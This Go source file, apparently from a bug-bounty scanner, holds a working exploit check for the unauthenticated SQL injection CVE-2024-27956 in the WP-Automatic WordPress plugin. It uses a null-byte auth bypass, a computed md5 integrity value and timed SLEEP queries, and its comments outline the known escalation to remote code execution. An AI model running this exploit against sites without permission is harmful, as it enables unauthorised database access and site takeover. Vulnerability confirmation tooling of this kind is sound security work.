package wpplugincve

import (
	"context"
	"crypto/md5"
	"encoding/hex"
	"fmt"
	"net/url"
	"time"
)

// ---- 6. WP-Automatic (ValvePress Automatic) unauthenticated SQL injection (CVE-2024-27956) ----
//
// WP-Automatic < 3.92.1 ships inc/csv.php as a standalone, directly-
// reachable endpoint (outside WordPress' own request pipeline --
// requires no nonce, no admin-ajax action, no capability check of any
// kind) that runs a GET-supplied "q" parameter AS A COMPLETE, VERBATIM
// SQL QUERY against the site's own database. Its only "protection" is
// an auth parameter the plugin's own code compares against empty
// string via wp_automatic_trim($auth) == ” -- trivially bypassed by
// sending a value (a null byte, %00, is what every independent public
// PoC uses and what this entry replicates) that trims to empty without
// literally BEING the empty string the raw equality check rejects --
// and an "integ" integrity parameter the plugin computes as a plain
// md5() of the query string itself, which does nothing to stop an
// attacker who can compute md5() just as easily (verified by hand
// against the exact PoC payload public writeups use: md5("SELECT
// IF(1=1,sleep(5),sleep(0))") really does equal the integ value those
// PoCs send).
//
// Confirmed with the EXACT SAME proportional-scaling, volatility-
// guarded time-based methodology as this catalog's own WP Statistics
// entry (see timingsqli.go) -- purely read-only (SELECT ... SLEEP(...)
// only, never a write/DDL statement), so this is safe to re-run
// indefinitely with zero persistent side effects. This deliberately
// stops at proving arbitrary SQL executes: the well-known escalation
// (blind-extract an admin session token or password hash, forge a
// session, upload a malicious plugin for full RCE) is a real,
// disclosed follow-on chain, but actually walking it would mean
// forging authentication and installing a plugin on a live production
// site -- exactly the kind of destructive, non-reversible action this
// catalog's own doc comment rules out automating.
const wpAutomaticPath = "/wp-content/plugins/wp-automatic/inc/csv.php"

var wpAutomaticTimingConfig = wpStatsTimingConfig // identical tuning; same underlying technique, different injection point

func wpAutomaticIntegrity(query string) string {
	sum := md5.Sum([]byte(query))
	return hex.EncodeToString(sum[:])
}

func wpAutomaticPayload(seconds int) string {
	return fmt.Sprintf("SELECT IF(1=1,SLEEP(%d),0)", seconds)
}

func wpAutomaticBaseline(label string) string {
	// A harmless, always-false-condition SELECT -- never sleeps, never
	// touches a real table, used purely to measure this target's own
	// ordinary response latency for THIS exact endpoint (a bare "GET
	// csv.php" with no query parameter at all would exercise a
	// different, unrelated code path and could have a meaningfully
	// different baseline latency, the same "baseline must match the
	// real injection point's own shape" discipline this project's
	// other timing checks already follow).
	return fmt.Sprintf("SELECT '%s'", label)
}

func exploitWPAutomaticSQLi(ctx context.Context, siteRoot string) (Finding, bool) {
	client := httpClient(ctx, 60*time.Second)
	targetURL := siteRoot + wpAutomaticPath

	buildQuery := func(q string) string {
		v := url.Values{"q": {q}, "auth": {"\x00"}, "integ": {wpAutomaticIntegrity(q)}}
		return v.Encode()
	}
	probe := getQueryProbe(client, targetURL, buildQuery)

	result, ok := timingSQLiConfirm(ctx, wpAutomaticTimingConfig,
		wpAutomaticBaseline("bbtool-baseline-1"), wpAutomaticBaseline("bbtool-baseline-2"),
		wpAutomaticPayload, probe)
	if !ok {
		return Finding{}, false
	}
	cfg := wpAutomaticTimingConfig

	exampleQuery := wpAutomaticPayload(cfg.sleepSeconds)
	reproduceURL := targetURL + "?" + buildQuery(exampleQuery)

	return Finding{
		Title:              "WP-Automatic unauthenticated arbitrary SQL execution confirmed (CVE-2024-27956)",
		Severity:           SeverityCritical,
		Exploited:          true,
		ConfirmabilityTier: TierExploited,
		Description: fmt.Sprintf(
			"inc/csv.php at %s ran a complete, attacker-supplied SQL query verbatim via the unauthenticated 'q' "+
				"parameter (the plugin's own auth check was bypassed with a null byte, and its integ integrity check "+
				"is just an md5() of the attacker's own query, computed and sent by bbtool the same way). A %ds SQL "+
				"sleep condition made the response take ~%s longer than baseline, doubling the sleep to %ds scaled "+
				"the delay proportionally to ~%s over baseline, and a third, much larger sleep (%ds) scaled up "+
				"proportionally again to ~%s over baseline -- ruling out ordinary network/GC jitter, a WAF/CDN's own "+
				"fixed throttle delay, and a target whose own baseline latency is simply volatile. This confirms "+
				"full, unauthenticated arbitrary SQL execution; bbtool stopped there -- the publicly disclosed "+
				"escalation (extract an admin session, forge auth, upload a malicious plugin for RCE) requires "+
				"forging authentication and installing a plugin, which this project never automates.",
			targetURL, cfg.sleepSeconds, result.gap1.Round(time.Millisecond), result.secondSecs,
			result.gap2.Round(time.Millisecond), result.thirdSecs, result.gap3.Round(time.Millisecond)),
		Evidence:   timingSQLiEvidence(cfg, result) + "\n\nReproduce: " + reproduceURL,
		URL:        targetURL,
		RawRequest: result.rawReq1,
	}, true
}
